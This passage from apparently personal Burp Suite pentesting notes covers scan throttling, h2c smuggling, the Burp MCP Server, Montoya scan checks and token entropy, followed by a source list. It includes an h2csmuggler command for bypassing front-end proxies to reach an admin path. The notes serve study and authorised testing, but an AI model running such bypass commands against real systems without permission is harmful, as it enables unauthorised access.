    target or getting blocked; slower ("Most complete"/"Deep") = better
    coverage of JS-heavy flows but long runtimes (2h30m crawl in
    PortSwigger's example).
  - Every recorded-login replay costs time; static headers/cookies are the
    fast path when safe.
  - Intruder resource pools: limit concurrent requests (50–100/sec normally;
    1 concurrent when the app locks accounts) — same principle applies to
    scan throttling.
  - A scan that lost its session silently tests nothing after the login page
    — always check the login state in the scan log (pre-scan check) before
    believing a clean result.
```

## 36. Other advanced techniques

```
H2C smuggling (cleartext HTTP/2 upgrade):
  Exploits the HTTP/2 cleartext (h2c) upgrade path to bypass front-end
  proxies that only inspect HTTP/1.1 — the upgrade request smuggles an h2c
  connection straight to the back-end. Tooling: h2csmuggler.py
  (python3 h2csmuggler.py -x https://TARGET/ http://TARGET/admin).

Burp MCP Server BApp — external AI clients driving Burp:
  The official PortSwigger MCP Server extension connects an external AI
  client to Burp, exposing Burp tools (including Collaborator payload
  generation/polling) as MCP tools. Review before enabling: listener
  binding, tool approvals, configuration-edit tools. Distinct from built-in
  Burp AI and from Montoya AI extensions — three different systems with
  separate data-flow and permission reviews.

Java custom scan checks via Montoya API (2025.9+):
  Release 2025.9 added custom scan checks written in Java through the
  Montoya API — a step beyond BChecks' BSL language: full Java, full
  Montoya access (scanner, Collaborator, Intruder APIs). The Bambda
  Workshop's Exercise C is the entry point; the Montoya api.scanner()
  registration calls are the same ones documented for extensions.

Sequencer at scale for token entropy:
  Pull 10k tokens (session ID, password-reset token, CSRF), measure entropy
  in Sequencer. Anything below ~64 bits effective entropy is
  brute-forceable. The v3 note covers Sequencer hands-on; the 10k-sample /
  64-bit rule is the professional threshold.
```

## Sources I learned from

- James Kettle, "HTTP Desync Attacks: Request Smuggling Reborn", PortSwigger Research — portswigger.net/research
- James Kettle, "Smashing the state machine: the true potential of web race conditions", PortSwigger Research — portswigger.net/research/smashing-the-state-machine
- James Kettle, "Practical Web Cache Poisoning", "Web Cache Entanglement", PortSwigger Research
- PortSwigger Web Security Academy — portswigger.net/web-security (request smuggling, race conditions, web cache deception, JWT, OAuth, WebSockets, GraphQL labs)
- HackTricks — GraphQL, JWT, SAML, gRPC-Web, rate-limit bypass
- ret0x2A, "Burp scan checks. Creating BCheck templates", HackMag — hackmag.com/coding/burp-bchecks
- wiki.appsec.fyi — Burp Collaborator
- PortSwigger, "Writing your first Burp Suite extension" — portswigger.com/burp/documentation
- TCM Security, "Burp Extension Dev Part 1" — tcm-sec.com
- marduc812, "Create a Burp Suite Extension Using the new Montoya API"
- Dana Epp, "A Step-by-Step Guide to Writing Extensions for API Pentesting in BurpSuite" — danaepp.com
- Foregenix, "Testing Problematic Authorisation Tokens With Burp"
- SecurityCipher, "Hacking GraphQL APIs in 2026" — securitycipher.com
- Cobalt, "Pentester Insights: Deep Dive in Web Cache Poisoning Attacks" — cobalt.io
- Undercode Testing — Auth Analyzer, Burp Intruder result analysis, private Collaborator
- YesWeHack, "PimpMyBurp #10: Hackvertor"
- ybugs.me, "Mastering OAuth Attacks: A Deep Dive into PortSwigger Labs"
- Hackers Manifest, "gRPC Pentesting" — hackersmanifest.com
- BreachLine, "JWT Attack Chains for Security Teams"

- James Kettle, "HTTP/2: The Sequel is Always Worse", PortSwigger Research, 2021 (updated 2025-09-03) — portswigger.net/research/http2
- James Kettle, "HTTP/1.1 Must Die: The Desync Endgame", PortSwigger Research, 2025
- James Kettle, "Browser-Powered Desync Attacks", PortSwigger Research
- PortSwigger Web Security Academy, "Advanced request smuggling" — portswigger.net/web-security/request-smuggling/advanced
- PortSwigger Web Security Academy, "Response queue poisoning" — portswigger.net/web-security/request-smuggling/advanced/response-queue-poisoning
- blogs.jsmon.sh, "HTTP/2 Request Smuggling: Why H2.CL, H2.TE, and Browser Desync Still Pay", 2026-05-27
- inphusecnotes, "http2-request-smuggling" cheatsheet
- PortSwigger, "Bambda Workshop | Burp, But Yours" — portswigger.net/burp-but-yours/bambda-workshop/
- PortSwigger, "Filtering the site map with scripts" (docs, updated 2026-11-20)
- cyberpath-hq.com, "Mastering Burp Suite Bambdas", 2024-09-19
- WarnHack, "Burp Suite Bambdas: Filter Traffic and Find Endpoints Faster"
- HackTricks, "DOM Invader" — desecurity.github.io/hacktricks
- PortSwigger, "Testing for client-side prototype pollution" (DOM Invader docs, updated 2026-12-02)
- Cobalt, "A Pentester's Guide to Prototype Pollution Attacks", 2023-01-02
- SkillMD, "Exploiting Prototype Pollution in JavaScript"
- PortSwigger Web Security Academy, "Prototype pollution"
- Yusuf AlMahmeed, "Blind OS Command Injection with Out-of-Band Data Exfiltration", 2026-10-10
- Portelcore Docs, "FIELD MANUAL 4.1: OUT-OF-BAND (OOB) EXFILTRATION"
- Grasp, "Out-of-Band SQLi: Data Exfiltration via DNS/HTTP"
- PortSwigger, 2025.2.3 and 2026.11 release notes
- PortSwigger blog, "Welcome to the next generation of Burp Suite: elevate your testing with Burp AI", 2025-03-31
- PortSwigger, "AI features in Burp Suite DAST" (docs, updated 2026-12-02)
- codeant.ai, "Burp AT and Burp AI in 2026: Features, Pricing, Limits"
- Preemptive Cyber Security, "AI Pentesting, Part 8: Burp Suite AI"
- penligent.ai, "Burp AI and Burp AT: Desktop Workflows, Enterprise Autonomy and Evidence"
- uprootsecurity.com, "Burp AI: Features, Credits & Pricing Explained (2026)"
- NotSoSecure, "Pentesting Web Service with anti CSRF token using BurpPro"
- TutorialsCenter, "Session Handling Rules and Macros"
- PortSwigger, "Best practices for scanning" (DAST docs, updated 2026-12-02)
- PortSwigger, "Using recorded logins" (DAST docs, updated 2026-12-02)
- PortSwigger, "Configuring application logins" (Professional docs, updated 2026-12-02)
- Undercode Testing, "Master Burp Suite Web Scanner & Crawler"
- Zaira Labs, "Burp Suite: Interactive HTTP proxy and automated web vulnerability scanner"
